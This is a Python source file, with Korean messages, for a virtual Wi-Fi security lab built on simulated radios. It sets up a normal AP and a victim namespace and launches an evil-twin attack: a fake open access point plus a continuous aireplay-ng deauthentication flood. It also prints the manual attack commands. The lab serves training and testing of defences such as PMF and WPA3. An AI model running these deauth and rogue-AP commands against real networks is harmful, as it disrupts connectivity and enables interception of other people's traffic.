        sec_txt = "WPA3-SAE (PMF 필수)" if st["wpa3_enabled"] else (
            "WPA2-PSK-SHA256 (PMF 필수)" if st["pmf_required"] else (
                "WPA2 (PMF 지원)" if st["pmf_mode"] == 1 else "WPA2-PSK (PMF 미사용)"
            )
        )
        roam_txt = "Open 로밍 차단" if st["open_roam_blocked"] else "Open 로밍 허용"
        print(f"  SSID / CH  : {self.essid} ({sec_txt} · {roam_txt}) / CH {self.channel}")
        print(f"  normal_ap  : {r['normal_ap']['name']} ({r['normal_ap']['mac']})")
        print(f"  fake_ap    : {r['fake_ap']['name']} ({r['fake_ap']['mac']})")
        print(f"  radio(mon) : {r['radio']['name']} (monitor, tshark 캡처 중)")
        print(f"  victim     : {r['victim']['name']} ({r['victim']['mac']}, netns={self.lab.victim_ns})")
        print(f"  대시보드   : {self.live_path} 실시간 연동 중")
        print("-" * 68)
        print("  [다른 터미널에서 공격 실행]")
        print("    1) 자동 공격 (가짜 OPEN AP + Deauth, Ctrl+C로 공격만 중지):")
        print("       sudo python3 -m practice.evil_lab --attack")
        print("    2) 또는 수동 명령으로 직접 실행 (대시보드 자동 감지):")
        print(f"       sudo LAB_IFACE={r['fake_ap']['name']} LAB_OPEN=1 LAB_NAT={'1' if self.nat_active else '0'} "
              f"LAB_AP_IP=192.168.60.1 LAB_NET=192.168.60.0 LAB_DHCP_START=192.168.60.50 LAB_DHCP_END=192.168.60.150 "
              f"LAB_WRITE_CONFIG=0 bash evil_twin/lab_victim_ap.sh")
        print(f"       sudo aireplay-ng --deauth 0 -a {r['normal_ap']['mac']} -D --ignore-negative-one {r['radio']['name']}")
        print("-" * 68)
        print("  종료하려면 Ctrl+C 를 누르세요. (가상 무선 장치와 네임스페이스를 자동 정리합니다)")
        print("=" * 68, flush=True)

    def run(self):
        try:
            self.setup()
            self.print_banner()
            with (self.output / "private" / "frames.jsonl").open("a", encoding="utf-8") as journal:
                last_tick = 0.0
                announced_normal_ready = False
                announced_normal_dead = False
                while not self.stopping:
                    self.drain_packets(journal)
                    now_t = time.monotonic()
                    if now_t - last_tick >= 1.0:
                        last_tick = now_t
                        normal_proc = self.processes.get("normal_ap")
                        if normal_proc is not None and normal_proc.poll() is not None and not announced_normal_dead:
                            announced_normal_dead = True
                            log_path = self.output / "private" / "normal_ap.log"
                            tail = ""
                            try:
                                tail = log_path.read_text(encoding="utf-8", errors="replace")[-600:].strip()
                            except OSError:
                                pass
                            msg = f"정상 AP(normal_ap) 프로세스가 조기 종료됐습니다 (code={normal_proc.returncode})."
                            self.warnings.append(msg)
                            print(f"\n[!] {msg}", file=sys.stderr, flush=True)
                            if tail:
                                print(tail, file=sys.stderr, flush=True)
                        if "normal_ap" in self.ready and not announced_normal_ready:
                            announced_normal_ready = True
                            print(f"[+] 정상 AP(normal_ap) 준비 완료: BSSID={self.ready['normal_ap']}", flush=True)
                        if "normal_ap" in self.ready and "normal" not in self.capture_started:
                            self.start_capture("normal", self.lab.roles["normal_ap"]["name"])
                        self.publish(status="running", active=True, cleanup_complete=False)
                        journal.flush()
                    time.sleep(0.2)
        except (RuntimeError, OSError, ValueError, subprocess.SubprocessError) as exc:
            self.errors.append(str(exc))
            print(f"[!] 오류: {exc}", file=sys.stderr)
        finally:
            self.shutdown()
        return 1 if self.errors else 0

    def shutdown(self):
        self.publish(status="stopping", active=True, cleanup_complete=False)
        for name in ("normal_ap", "capture-fake", "capture-normal", "capture-radio", *list(self.processes)):
            proc = self.processes.pop(name, None)
            if proc is not None:
                _stop_proc(proc, timeout=6)
        for reader in self.readers:
            reader.join(timeout=2)
        try:
            with (self.output / "private" / "frames.jsonl").open("a", encoding="utf-8") as journal:
                self.drain_packets(journal)
        except OSError:
            pass
        self.errors.extend(self.lab.close())
        try:
            if self.state_path.exists():
                self.state_path.unlink()
        except OSError:
            pass
        self.publish(
            status="failed" if self.errors else "finished",
            active=False,
            cleanup_complete=not self.errors,
        )


def run_cli_attack(channel_override=None):
    """Terminal 2 helper: launch fake OPEN AP + Deauth against the active virtual lab."""
    if not hasattr(os, "geteuid") or os.geteuid() != 0:
        print("[!] Root 권한이 필요합니다. sudo로 실행하세요.", file=sys.stderr)
        return 1
    state_path = _lab_state_path()
    if not state_path.is_file():
        print(
            "[!] 실행 중인 가상 Evil Twin 실습망을 찾지 못했습니다.\n"
            "    먼저 다른 터미널에서 'sudo python3 -m practice.evil_lab'을 실행하세요.",
            file=sys.stderr,
        )
        return 1
    state = json.loads(state_path.read_text(encoding="utf-8"))
    roles = state.get("roles") or {}
    fake_iface = roles.get("fake_ap", {}).get("name")
    radio_iface = roles.get("radio", {}).get("name")
    normal_bssid = roles.get("normal_ap", {}).get("mac")
    channel = int(channel_override or state.get("channel") or DEFAULT_CHANNEL)
    essid = state.get("essid") or DEFAULT_ESSID
    uplink = state.get("uplink") or ""
    nat_flag = "1" if state.get("nat") else "0"

    if not fake_iface or not radio_iface or not normal_bssid:
        print("[!] lab_state.json에 인터페이스 정보가 불완전합니다.", file=sys.stderr)
        return 1
    for binary in ("hostapd", "dnsmasq", "aireplay-ng"):
        if not shutil.which(binary):
            print(f"[!] 필수 도구 누락: {binary}", file=sys.stderr)
            return 1

    workdir = _log_root() / "scenarios" / "evil-twin" / "cli_fake_ap"
    workdir.mkdir(parents=True, exist_ok=True)
    env = dict(
        os.environ,
        LAB_IFACE=fake_iface,
        LAB_CHANNEL=str(channel),
        LAB_UPLINK=uplink,
        LAB_NAT=nat_flag,
        LAB_WORKDIR=str(workdir),
        LAB_LOCK_FILE=f"/run/lock/wfsat-ap-{fake_iface}.lock",
        LAB_ESSID=essid,
        LAB_OPEN="1",
        LAB_AP_IP="192.168.60.1",
        LAB_NET="192.168.60.0",
        LAB_DHCP_START="192.168.60.50",
        LAB_DHCP_END="192.168.60.150",
        LAB_WRITE_CONFIG="0",
    )

    print(f"[*] 가짜 AP(OPEN) 시작: {fake_iface} (SSID={essid}, CH={channel})")
    fake_proc = subprocess.Popen(
        ["bash", "evil_twin/lab_victim_ap.sh", "--session", fake_iface],
        cwd=ROOT, env=env, stdin=subprocess.DEVNULL,
        stdout=subprocess.PIPE, stderr=subprocess.STDOUT, start_new_session=True,
    )
    deauth_proc = None
    stopping = False

    def _handle_stop(*_):
        nonlocal stopping
        stopping = True

    signal.signal(signal.SIGINT, _handle_stop)
    signal.signal(signal.SIGTERM, _handle_stop)

    try:
        ready_bssid = None
        deadline = time.monotonic() + 20
        while not stopping and time.monotonic() < deadline:
            if fake_proc.poll() is not None:
                print(f"[!] 가짜 AP 프로세스가 조기 종료됐습니다 (code={fake_proc.returncode}).", file=sys.stderr)
                return 1
            line = fake_proc.stdout.readline()
            if not line:
                time.sleep(0.1)
                continue
            text = line.decode("utf-8", "replace").rstrip()
            values = text.split("\t")
            if len(values) >= 6 and values[:2] == ["WFSAT-AP", "ready"]:
                ready_bssid = values[3].lower()
                break
        if stopping:
            return 0
        if not ready_bssid:
            print("[!] 가짜 AP 준비 로그(WFSAT-AP ready) 대기 시간 초과.", file=sys.stderr)
            return 1

        # Continue draining fake_proc stdout so lab_victim_ap.sh never blocks on a full pipe.
        fake_log_path = workdir / "fake_ap.log"
        def _drain_fake():
            try:
                with fake_log_path.open("ab") as fh:
                    for raw_line in iter(fake_proc.stdout.readline, b""):
                        fh.write(raw_line)
                        fh.flush()
            except OSError:
                pass
        threading.Thread(target=_drain_fake, daemon=True).start()

        # Re-lock monitor radio channel before injection to avoid channel mismatch / -1 drift.
        _run(["iw", "dev", radio_iface, "set", "channel", str(channel)], check=False)

        deauth_log_path = workdir / "deauth.log"
        print(f"[+] 가짜 AP 준비 완료: BSSID={ready_bssid}")
        print(f"[*] Deauth 전송 시작: 대상 정상 AP={normal_bssid}, 송신={radio_iface} (CH {channel}, -D)")
        print("    (공격만 중지하려면 Ctrl+C — 정상 AP·캡처·대시보드는 계속 유지됩니다)", flush=True)
        deauth_fh = deauth_log_path.open("wb")
        try:
            deauth_proc = subprocess.Popen(
                ["aireplay-ng", "--deauth", "0", "-a", normal_bssid, "-D", "--ignore-negative-one", radio_iface],
                cwd=ROOT, stdin=subprocess.DEVNULL, stdout=deauth_fh, stderr=subprocess.STDOUT,
                start_new_session=True,
            )
        finally:
            deauth_fh.close()
        while not stopping:
            if fake_proc.poll() is not None:
                print(f"\n[!] 가짜 AP(fake_ap)가 종료되었습니다 (code={fake_proc.returncode}). 로그: {fake_log_path}", file=sys.stderr, flush=True)
                try:
                    tail = fake_log_path.read_text(encoding="utf-8", errors="replace")[-600:].strip()
                    if tail:
                        print(tail, file=sys.stderr, flush=True)
                except OSError:
                    pass
                break
            if deauth_proc.poll() is not None:
                print(f"\n[!] aireplay-ng(Deauth)가 종료되었습니다 (code={deauth_proc.returncode}). 로그: {deauth_log_path}", file=sys.stderr, flush=True)
                try:
                    tail = deauth_log_path.read_text(encoding="utf-8", errors="replace")[-600:].strip()
                    if tail:
                        print(tail, file=sys.stderr, flush=True)
                except OSError:
                    pass
                break
            time.sleep(0.5)
        return 0
    finally:
        print("\n[*] Evil Twin 공격 중지 중 (가짜 AP + Deauth 종료)...", flush=True)
        _stop_proc(deauth_proc, timeout=4)
        _stop_proc(fake_proc, timeout=8)
        print("[+] 공격 종료 완료. 정상 AP와 대시보드 캡처는 유지됩니다.")


def print_status():
    state_path = _lab_state_path()
    if state_path.is_file():
        print(state_path.read_text(encoding="utf-8"))
    else:
        print("실행 중인 가상 Evil Twin 랩 상태 파일(lab_state.json)이 없습니다.")
    radios = list_hwsim_radios()
    print(f"호스트 mac80211_hwsim 라디오: {len(radios)}개")
    for r in radios:
        print(f"  - {r['name']} ({r['phy']}, {r['mac']}, mode={r['mode']})")
    print(f"가상 단말 네임스페이스({DEFAULT_VICTIM_NS}): {'존재' if DEFAULT_VICTIM_NS in _existing_namespaces() else '없음'}")
    return 0


def run_cleanup(unload_hwsim=False):
    if not hasattr(os, "geteuid") or os.geteuid() != 0:
        print("[!] Root 권한이 필요합니다.", file=sys.stderr)
        return 1
    if DEFAULT_VICTIM_NS in _existing_namespaces():
        _run(["ip", "netns", "del", DEFAULT_VICTIM_NS], check=False)
        print(f"[+] 네임스페이스 삭제: {DEFAULT_VICTIM_NS}")
    state_path = _lab_state_path()
    if state_path.exists():
        state_path.unlink()
        print(f"[+] 상태 파일 삭제: {state_path}")
    if unload_hwsim and Path("/sys/module/mac80211_hwsim").exists():
        res = _run(["modprobe", "-r", "mac80211_hwsim"], check=False)
        if res.returncode == 0:
            print("[+] mac80211_hwsim 모듈 언로드 완료")
        else:
            print(f"[!] mac80211_hwsim 언로드 실패: {res.stderr.strip()}", file=sys.stderr)
            return 1
    return 0


def main(argv=None):
    parser = argparse.ArgumentParser(description="WFSAT Evil Twin 가상 무선 실습망 (mac80211_hwsim) 및 콘솔-대시보드 연동")
    parser.add_argument("--attack", action="store_true", help="실행 중인 가상 랩에 가짜 AP(OPEN) + Deauth 공격 실행")
    parser.add_argument("--status", action="store_true", help="현재 가상 랩 및 hwsim 인터페이스 상태 확인")
    parser.add_argument("--cleanup", action="store_true", help="잔여 가상 단말 네임스페이스 및 상태 파일 정리")
    parser.add_argument("--unload-hwsim", action="store_true", help="--cleanup 시 mac80211_hwsim 모듈도 언로드")
    parser.add_argument("--channel", type=int, default=DEFAULT_CHANNEL, help="2.4GHz 채널 (1-11, 기본 6)")
    parser.add_argument("--essid", default=DEFAULT_ESSID, help="실습 AP SSID (기본 test_lab)")
    parser.add_argument("--passphrase", default=DEFAULT_PASS, help="정상 AP WPA2 암호 (기본 labpass123)")
    parser.add_argument("--no-normal-ap", action="store_true", help="정상 AP를 자동 시작하지 않고 수동 실행")
    parser.add_argument("--no-victim", action="store_true", help="가상 피해자 단말을 자동 시작하지 않음")
    parser.add_argument("--no-nat", action="store_true", help="인터넷 NAT 없이 오프라인 가상 랩으로 실행")
    parser.add_argument("--pmf", type=int, choices=(0, 1, 2), default=0, help="정상 AP/가상 단말 802.11w PMF 모드 (0=미사용, 1=지원, 2=필수)")
    parser.add_argument("--wpa3", action="store_true", help="정상 AP/가상 단말을 WPA3-SAE (PMF 필수)로 실행")
    parser.add_argument("--block-open", action="store_true", help="가상 단말의 개방형(OPEN) 자동 로밍 프로필 제거")
    args = parser.parse_args(argv)

    if args.status:
        return print_status()
    if args.cleanup:
        return run_cleanup(unload_hwsim=args.unload_hwsim)
    if args.attack:
        return run_cli_attack(channel_override=args.channel if args.channel != DEFAULT_CHANNEL else None)

    monitor = EvilCliMonitor(
        channel=args.channel,
        essid=args.essid,
        passphrase=args.passphrase,
        start_normal_ap=not args.no_normal_ap,
        start_victim=not args.no_victim,
        enable_nat=not args.no_nat,
        allow_open_roam=not args.block_open,
        pmf_mode=2 if args.wpa3 else args.pmf,
        wpa3_mode="1" if args.wpa3 else "0",
    )

    def _stop(*_):
        monitor.stopping = True

    signal.signal(signal.SIGINT, _stop)
    signal.signal(signal.SIGTERM, _stop)
    signal.signal(signal.SIGHUP, _stop)
    return monitor.run()


if __name__ == "__main__":
    sys.exit(main())
